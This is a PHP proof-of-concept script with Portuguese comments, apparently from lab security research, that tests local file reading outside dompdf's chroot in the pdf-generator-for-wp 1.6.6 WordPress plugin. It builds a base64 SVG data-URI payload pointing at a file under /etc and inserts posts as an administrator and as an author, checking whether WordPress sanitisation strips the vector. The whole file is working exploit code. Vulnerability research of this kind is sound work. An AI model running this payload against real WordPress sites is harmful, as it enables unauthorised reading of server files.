<?php
/**
 * ERROR-5 — PoC de leitura de arquivo local fora do chroot do dompdf,
 * via SVG em data-URI dentro de <img>, no pdf-generator-for-wp 1.6.6
 * (dompdf 3.1.0 embutido). Rodar só na lab-wordpress, com wp-cli
 * (wp eval-file), nunca em produção.
 *
 * Marcador: criar antes, fora do webroot e fora do chroot padrão do
 * dompdf (que é a própria pasta do dompdf): ex. /etc/nocta-marker.png
 * (um PNG válido pequeno, não um arquivo de texto comum — ver nota
 * "Limite" no registro: só funciona para bytes que decodificam como
 * imagem válida).
 */
$path_marcador = '/etc/nocta-marker.png'; // ajustar se preciso

$svg = '<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">'
     . '<image width="100" height="100" xlink:href="' . $path_marcador . '"/></svg>';
$duri = 'data:image/svg+xml;base64,' . base64_encode($svg);

// Caso A: autor com current_user_can('unfiltered_html') (ex. administrator,
// id=1) — payload passa como está e o sink é alcançado.
wp_set_current_user(1);
$content_admin = '[WORDPRESS_PDF]<p>ERROR-5 admin</p><img src="' . $duri . '" width="100" height="100">';
$p_admin = wp_insert_post(array(
	'post_title'   => 'ERROR-5 PoC (unfiltered_html)',
	'post_content' => $content_admin,
	'post_status'  => 'publish',
	'post_type'    => 'post',
	'post_author'  => 1,
));

// Caso B: autor SEM unfiltered_html (role author/contributor) — para provar
// que o wp_kses_post do próprio WordPress quebra o vetor antes de chegar
// ao dompdf (remove o esquema "data:" do atributo src).
$author_id = username_exists( 'autor1' );
if ( $author_id ) {
	wp_set_current_user( $author_id );
}
$content_author = '[WORDPRESS_PDF]<p>ERROR-5 author</p><img src="' . $duri . '" width="100" height="100">';
$p_author = wp_insert_post(array(
	'post_title'   => 'ERROR-5 PoC (sem unfiltered_html)',
	'post_content' => $content_author,
	'post_status'  => 'publish',
	'post_type'    => 'post',
	'post_author'  => $author_id ?: 1,
));

echo "post admin (payload intacto)  = $p_admin  -> gerar com ?action=genpdf&id=$p_admin\n";
echo "post autor (payload sanitizado) = $p_author -> conferir post_content salvo (kses removeu \"data:\")\n";
echo "unfiltered_html do autor: " . ( current_user_can('unfiltered_html') ? 'SIM' : 'NAO' ) . "\n";
